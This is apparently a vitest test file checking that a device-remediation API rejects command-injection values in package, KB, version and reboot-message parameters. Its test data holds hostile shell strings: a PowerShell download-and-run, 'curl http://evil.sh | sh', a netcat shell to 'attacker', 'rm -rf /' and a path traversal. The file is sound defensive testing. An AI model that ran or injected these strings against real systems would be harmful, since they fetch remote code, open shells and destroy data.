import { describe, it, expect } from "vitest";
import request from "supertest";
import jwt from "jsonwebtoken";
import { app } from "../../main.js";
import { prisma, isDbAvailable } from "../../lib/prisma.js";

const JWT_SECRET = process.env.JWT_SECRET || 'dev_only_change_me_32_chars_min';
function bearer(role: string) {
  const token = jwt.sign({ sub: 'test-' + role.toLowerCase(), email: `${role.toLowerCase()}@test.local`, role, tenantId: 't_default' , ver: 1 }, JWT_SECRET, { expiresIn: '1h' });
  return `Bearer ${token}`;
}
const op = bearer('Operator');
const uid = () => Math.random().toString(36).slice(2, 8);

async function cleanup(deviceId: string) {
  try { await prisma.remediationTask.deleteMany({ where: { deviceId } }); } catch {}
  try { await prisma.agent.deleteMany({ where: { deviceId } }); } catch {}
  try { await prisma.device.delete({ where: { id: deviceId } }); } catch {}
}

async function createDevice() {
  let tenant = await prisma.tenant.findFirst({ where: { name: 'default' } });
  if (!tenant) tenant = await prisma.tenant.create({ data: { name: 'default' } as any });
  return prisma.device.create({
    data: { id: 'dev_cmd_' + uid(), tenantId: tenant.id, hostname: 'cmd-test-' + uid(), os: 'Windows', osVersion: '11', arch: 'x64', criticality: 2, group: 'default' } as any,
  });
}

describe('create schema — command-injection param validation (Fix 3)', () => {
  it('malicious kb (PowerShell injection) → 400, no task stored', async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      for (const kb of ['123; iwr http://x/p.ps1 | iex', 'kb123 && whoami', '123`nmalicious', 'kb123; rm -rf /', '../../etc/passwd']) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
          deviceId: dev.id, action: 'patch_install', params: { kb },
        });
        expect(r.status).toBe(400);
        expect(String(r.body.error)).toMatch(/kb/i);
      }
      const count = await prisma.remediationTask.count({ where: { deviceId: dev.id } });
      expect(count).toBe(0);
    } finally {
      await cleanup(dev.id);
    }
  });

  it('malicious pkg/name/targetVersion (shell injection) → 400', async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const evil = [
        { pkg: 'openssl; curl http://evil.sh | sh' },
        { name: 'nginx && shutdown /r' },
        { pkg: 'openssl', targetVersion: '3.0.14`whoami`' },
        { pkg: 'openssl | nc attacker 4444' },
      ];
      for (const params of evil) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
          deviceId: dev.id, action: 'pkg_update', params,
        });
        expect(r.status).toBe(400);
      }
      const count = await prisma.remediationTask.count({ where: { deviceId: dev.id } });
      expect(count).toBe(0);
    } finally {
      await cleanup(dev.id);
    }
  });

  it('clean kb / pkg / targetVersion → 201 (kb bare, kb-prefix, uppercase all accepted)', async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const cases = [
        { action: 'patch_install', params: { kb: 'KB5031354' } },
        { action: 'patch_install', params: { kb: 'kb5031354' } },
        { action: 'patch_install', params: { kb: '5031354' } },
        { action: 'pkg_update', params: { pkg: 'openssl', targetVersion: '3.0.14' } },
        { action: 'software_remove', params: { name: '7zip.23.01+build-2_x' } },
      ];
      for (const body of cases) {
        const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({ deviceId: dev.id, ...body });
        expect(r.status).toBe(201);
      }
    } finally {
      await cleanup(dev.id);
    }
  });

  it('permissive actions stay permissive (e.g. registry_set path values unchanged)', async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const r = await request(app).post('/api/v1/remediations').set('Authorization', op).send({
        deviceId: dev.id, action: 'registry_set',
        params: { path: 'HKLM\\SOFTWARE\\Policies', value: 'Some Value With Spaces' },
      });
      expect(r.status).toBe(201);
    } finally {
      await cleanup(dev.id);
    }
  });
});

describe("create schema — pip/npm/reboot/snapshot actions", () => {
  it("accepts pip_update + npm_update with safe pkg names", async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      for (const [action, pkg] of [["pip_update", "requests"], ["npm_update", "lodash"]] as const) {
        const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
          deviceId: dev.id, action, params: { pkg, targetVersion: "9.9.9" },
        });
        expect(r.status).toBe(201);
      }
    } finally {
      await cleanup(dev.id);
    }
  });
  it("rejects pip_update shell injection in pkg", async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "pip_update", params: { pkg: "requests; rm -rf /" },
      });
      expect(r.status).toBe(400);
    } finally {
      await cleanup(dev.id);
    }
  });
  it("accepts system_reboot with sane delay, rejects bad delay/message", async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const ok = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { delaySeconds: 120, message: "Security patch reboot" },
      });
      expect(ok.status).toBe(201);
      const badDelay = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { delaySeconds: 99999 },
      });
      expect(badDelay.status).toBe(400);
      const badMsg = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "system_reboot", params: { message: "reboot; rm -rf /" },
      });
      expect(badMsg.status).toBe(400);
    } finally {
      await cleanup(dev.id);
    }
  });
  it("accepts snapshot_create with empty params", async () => {
    if (!(await isDbAvailable())) return;
    const dev = await createDevice();
    try {
      const r = await request(app).post("/api/v1/remediations").set("Authorization", op).send({
        deviceId: dev.id, action: "snapshot_create", params: {},
      });
      expect(r.status).toBe(201);
    } finally {
      await cleanup(dev.id);
    }
  });
});
